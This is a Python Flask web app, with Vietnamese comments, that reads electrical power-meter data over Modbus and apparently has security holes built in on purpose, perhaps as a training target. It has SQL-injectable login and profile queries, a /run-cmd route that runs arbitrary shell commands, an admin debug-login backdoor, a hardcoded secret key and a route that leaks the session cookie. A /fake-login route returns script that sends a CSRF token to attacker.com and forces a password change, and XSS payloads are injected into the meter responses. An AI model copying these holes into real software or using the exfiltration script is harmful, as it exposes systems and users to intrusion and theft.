from flask import Flask, render_template, request, redirect, url_for, jsonify, session, make_response
from pymodbus.client.sync import ModbusSerialClient ,ModbusTcpClient as ModbusClient
from pymodbus.client.sync import ModbusTcpClient as ModbusClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadDecoder
import sqlite3
import os
import random
import string
from plc_control import set_do1
# -*- coding: utf-8 -*-
csrf_tokens = {}

def generate_csrf_token():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=32))
app = Flask(__name__, template_folder='templates')
app.secret_key = 'supersecretkey'
# HÃ m kiá»ƒm tra tÃ i khoáº£n vá»›i SQL Injection
def validate_login(username, password):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    # CÃ¢u truy váº¥n dá»… bá»‹ táº¥n cÃ´ng SQL Injection
    query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return user
@app.route('/change-password', methods=['GET', 'POST'])
def change_password():
    if 'user' not in session:
        return redirect(url_for('login'))
    
    user = session['user']
    token = csrf_tokens.get(user, generate_csrf_token())
    csrf_tokens[user] = token
    
    if request.method == 'POST':
        csrf_token = request.form.get('csrf_token')
        new_password = request.form.get('new_password')
        
        if csrf_token != csrf_tokens.get(user):
            return "CSRF Token Invalid!", 403
        
        return f"Password for {user} changed to {new_password}!"
    
    return f'''
        <form method="post">
            <input type="hidden" name="csrf_token" value="{token}">
            New Password: <input type="password" name="new_password">
            <input type="submit" value="Change Password">
        </form>'''
@app.route('/debug-login')
def debug_login():
    session['user'] = 'admin'
    return render_template('index123m.html', user=session['user'])
@app.route('/profile/<userid>')
def get_profile(userid):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    query = f"SELECT * FROM users WHERE id = {userid}"  # L?i IDOR
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return f"User Info: {user}"
@app.route('/run-cmd', methods=['GET'])
def run_cmd():
    cmd = request.args.get('cmd', '')
    result = os.popen(cmd).read()
    return f"Output: <pre>{result}</pre>"
def dump_database():
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users")
    users = cursor.fetchall()
    conn.close()
    return users
@app.route('/', methods=['GET', 'POST'])
def login():
    error = None
    dumped_data = None
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        if validate_login(username, password):
            session['user'] = username
        
            return redirect(url_for('index'))
        if "<script>" in username:  # Nếu nhập script thì ghi log
            with open("xss_log.txt", "a") as log:
                log.write(f"XSS Payload: {username} , {password}\n")
            session['user'] = username
        if "' OR '1'='1" in username:
            dumped_data = dump_database()
    
    return render_template('login.html', error=error, dumped_data=dumped_data)
@app.route('/show-cookie')
def show_cookie():
    user_cookie = request.cookies.get('session')
    user = session.get('user', 'guest')
    csrf_token = csrf_tokens.get(user, 'No Token')
    return f"Your session cookie: {user_cookie} | CSRF Token: {csrf_token}"

@app.route('/fake-login')
def fake_login():
    return '''
        <script>
            var csrfToken = document.querySelector("input[name=csrf_token]").value;
            fetch("http://attacker.com/steal?token=" + csrfToken);

            fetch("/change-password", {
                method: "POST",
                headers: { "Content-Type": "application/x-www-form-urlencoded" },
                body: "csrf_token=" + csrfToken + "&new_password=hacked"
            });
        </script>
    '''
def validator(instance):
    if not instance.isError():
        decoder = BinaryPayloadDecoder.fromRegisters(
            instance.registers,
            byteorder=Endian.Big,
            wordorder=Endian.Little
        )
        return float(decoder.decode_32bit_float())
    else:
        return None
# Trang Ä‘á»c thÃ´ng sá»‘
@app.route('/index', methods=['GET', 'POST'])
def index():
    if 'user' not in session:
        return redirect(url_for('login'))
    return render_template('index123m.html', user=session['user'])

# ÄÄƒng xuáº¥t
@app.route('/logout')
def logout():
    session.pop('user', None)
    return redirect(url_for('login'))
def read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit):
    try:
        modbus = ModbusSerialClient( method='rtu',port='COM9', baudrate=9600, timeout=1, parity='E', bytesize=8)
        modbus.connect()
        
        # Define the list of all parameters with their register addresses
        parameter_map = {
            'A1': 3928,
            'A2': 3942,
            'A3': 3956,
            'VLL': 3908,
            'VLN': 3910,
            'V12': 3924,
            'V23': 3938,
            'V31': 3952,
            'PF1': 3922,
            'PF2': 3936,
            'PF3': 3950,
            'Frequency': 3914
        }

        results = {}
        for param, address in parameter_map.items():
            value = validator(modbus.read_holding_registers(address, 2, unit=unit))
            results[param] = value

        modbus.close()
        return results
    except Exception as e:
        return str(e)
def read_m4m30_data():
    client = ModbusClient("192.168.1.41", port=502)  # Sai vì thiếu framer
    if not client.connect():
        return {"error": "Không thể kết nối đến M4M30"}

    try:
        reg_map = {
            "VLN": 4096, "V12": 4104, "V23": 4106, "V31": 4108,
            "A1": 4112, "PF1": 4118, "Frequency": 4166
        }
        results = {}
        for key, reg in reg_map.items():
            response = client.read_holding_registers(reg, 2, unit=1)
            if response.isError():
                results[key] = None
            else:
                value = (response.registers[0] << 16) + response.registers[1] # Convert 32-bit
                if key == "Frequency":
                    value = value / 1000.0  

                results[key] = value
        client.close()
        return results
    except Exception as e:
        return {"error": str(e)}

@app.route('/read-all-data', methods=['POST'])

def read_all_data():
    device = request.json['device']
    # Thiáº¿t láº­p thÃ´ng sá»‘ máº·c Ä‘á»‹nh cho PM1200 hoáº·c MFM384-C
    if device == "PM1200":
        port = "/dev/ttyUSB0"
        baudrate = 9600
        timeout = 1
        parity = 'N'
        bytesize = 8
        unit = 1
        data_results = read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit)
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    elif device == "MFM384-C":
        port = "/dev/ttyUSB1"
        baudrate = 19200
        timeout = 2
        parity = 'N'
        bytesize = 8
        unit = 1
        data_results = read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit)
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    elif device == "M4M30":
        data_results = read_m4m30_data()  # Không cần truyền tham số
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    else:
        return jsonify({"error": "Thiết bị không hợp lệ"}), 400

    return jsonify(data_results)

def validator(instance):
    if not instance.isError():
        print(f"Raw registers: {instance.registers}")
        decoder = BinaryPayloadDecoder.fromRegisters(
            instance.registers,
            byteorder=Endian.Big,
            wordorder=Endian.Little
        )
        value = float(decoder.decode_32bit_float())
        print(f"Decoded value: {value}")
        return value
    else:
        print("Error reading register")
        return None

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5100, debug=True)
